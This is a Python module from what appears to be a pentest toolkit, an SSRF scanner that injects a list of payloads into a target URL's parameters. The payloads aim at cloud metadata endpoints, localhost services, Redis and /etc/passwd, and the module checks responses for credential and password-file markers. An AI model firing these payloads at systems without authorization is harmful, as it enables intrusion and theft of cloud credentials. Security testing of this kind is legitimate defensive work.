"""FADI Module: SSRF Scanner | Category: Web"""
import sys, os
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', '..'))
from core.base_module import BaseModule

class FADIModule(BaseModule):
    name = "SSRF Scanner"
    description = "Tests for Server-Side Request Forgery vulnerabilities in parameters"
    category = "web"
    tags = ["ssrf", "web", "vulnerability", "owasp"]
    termux = True
    kali   = True
    dependencies = ["requests"]

    PAYLOADS = [
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1/",
        "http://localhost/",
        "http://0.0.0.0/",
        "http://[::1]/",
        "http://metadata.google.internal/",
        "http://169.254.169.254/metadata/instance",
        "dict://127.0.0.1:6379/info",
        "file:///etc/passwd",
        "gopher://127.0.0.1:80/_GET / HTTP/1.0",
    ]

    def run(self, target=None, session=None, **kwargs):
        try:
            import requests
            from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
        except ImportError:
            return "Missing: pip install requests"

        url = target or input("  Enter URL with parameter (e.g. https://site.com/fetch?url=): ").strip()
        if not url.startswith("http"):
            url = "https://" + url

        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        if not params:
            param = input("  Enter parameter name to test (e.g. url, src, path): ").strip()
            if not param: return "No parameter provided."
            params = {param: ["https://example.com"]}

        print(f"\n  Testing {len(params)} parameter(s) for SSRF...\n")
        findings = []

        for param in params:
            for payload in self.PAYLOADS:
                test_params = dict(params)
                test_params[param] = [payload]
                test_url = urlunparse(parsed._replace(
                    query=urlencode(test_params, doseq=True)
                ))
                try:
                    r = requests.get(test_url, timeout=5,
                                     headers={"User-Agent": "Mozilla/5.0"},
                                     allow_redirects=False)
                    indicators = [
                        "ami-id", "instance-id", "local-ipv4",
                        "root:x:0:0", "computeMetadata",
                        "meta-data", "iam/security-credentials"
                    ]
                    if any(i in r.text for i in indicators):
                        findings.append(
                            f"  [CRITICAL] SSRF confirmed!\n"
                            f"  Param: {param}\n"
                            f"  Payload: {payload}\n"
                            f"  Response snippet: {r.text[:100]}\n"
                        )
                        print(f"  [CRITICAL] SSRF on param '{param}' with {payload[:40]}")
                        break
                    elif r.status_code in [200, 301, 302] and len(r.text) > 0:
                        findings.append(
                            f"  [POTENTIAL] Param '{param}' fetched payload "
                            f"(HTTP {r.status_code}) — manual verification needed\n"
                        )
                except Exception:
                    pass

        output = f"\n  SSRF scan complete — {len(findings)} finding(s)\n\n"
        output += "\n".join(findings) if findings else "  No SSRF indicators found.\n"
        if session:
            session["log"].append({"action": f"SSRF scan: {url}"})
        return output
